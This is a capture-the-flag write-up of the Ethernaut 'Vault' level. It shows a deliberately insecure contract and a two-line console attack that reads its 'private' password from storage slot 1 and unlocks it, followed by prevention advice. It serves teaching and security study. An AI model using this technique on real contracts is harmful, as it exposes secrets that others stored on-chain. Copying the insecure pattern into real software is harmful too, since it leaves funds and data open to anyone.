# [Challenge 8: Vault](https://ethernaut.openzeppelin.com/level/0xB7257D8Ba61BD1b3Fb7249DCd9330a023a5F3670)

The goal of this challenge is to unlock the vault.
```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Vault {
    bool public locked;
    bytes32 private password;

    constructor(bytes32 _password) {
        locked = true;
        password = _password;
    }

    function unlock(bytes32 _password) public {
        if (password == _password) {
            locked = false;
        }
    }
}
```

## 1. Understand.
This contract aims to secure the password by marking it `private`. The idea is simple -- since no one can access `password` via an automatically created getter function (like with `locked` and its `await contract.locked()`), the content of the variable is secure.

## 2. Hypothesize.
However, this is not true. Indeed, one cannot access the `private` variable via a plain getter, but there is no obstacle to access the storage . We see that `password` was decalred after `locked`, so its storage slot number is `1` (since `bool`s take the entire slot as well as `bytes32`).

That means we can get `password` by reading the storage slot `1`.

**The attack is:**
1. Get the `password` from the storage;
2. Unlock the vault using `password`.

## 3. Attack.
Ethernaut provides us with an instrument for storage access, so I'm going to use the console.

**Step 1: Password**
```js
const password = await web3.eth.getStorageAt(await instance, 1);
```

**Step 2: Unlock**
```js
await contract.unlock(password);
```

### **Challenge solved.**

## 4. Prevent.
The main recommendation here is obvious: **never store sensitive and secret information on the blockchain**. Marking variables as `private` instead of `public` does not prevent anyone from reading them -- it just defines the way of doing it.

However, if there is such necessary to operate with sensitive information on the blockchain, one should absolutely use encryption. But the decryption key should **never** be put for the public access -- store it by yourself.

*By the way, even better approach here would be using zero-knowledge proofs that allow to check wether someone has an access to the secret information or not without the necessity of revealing that information or the secret key!*

## 5. What I learned.
New lesson for me here was not the fact that everything is visible on the blockchain, but the way of reading the data. I didn't know exactly how it's done, but now I know several ways of doing it:

**1. JavaScript:**

```js
await web3.eth.getStorageAt(await targetAddress, slot);
```

The most convenient and clean approach so far -- direct and explicit.

**2. Solidity:**

One must use `delegatecall` to run the function of the called contract. The main issue here would be the lack of the desired function that allows to rewrite or read the `private` variable in the called contract. Apart from that, there might be many additional restrictions to it, so this way of accessing the storage is very unstable.

However, in terms of interacting with *your own contract's storage* directly, one can rely on `assembly` for

Reading:

```solidity
assembly {
    result := sload(0)
}
```

and Writing:

```solidity
assembly {
    sstore(0, newValue)
}
```

But once again, no access to another contract's storage.

**3. Foundry and other Solidity tools:**

```bash
cast storage <CONTRACT_ADDRESS> <SLOT> --rpc-url <RPC_URL>
```

I guess this is the most convenient way to interact with any contract's storage *in Solidity* -- it's simple, explicit and does not require complicated constructions such as `delegatecall` etc.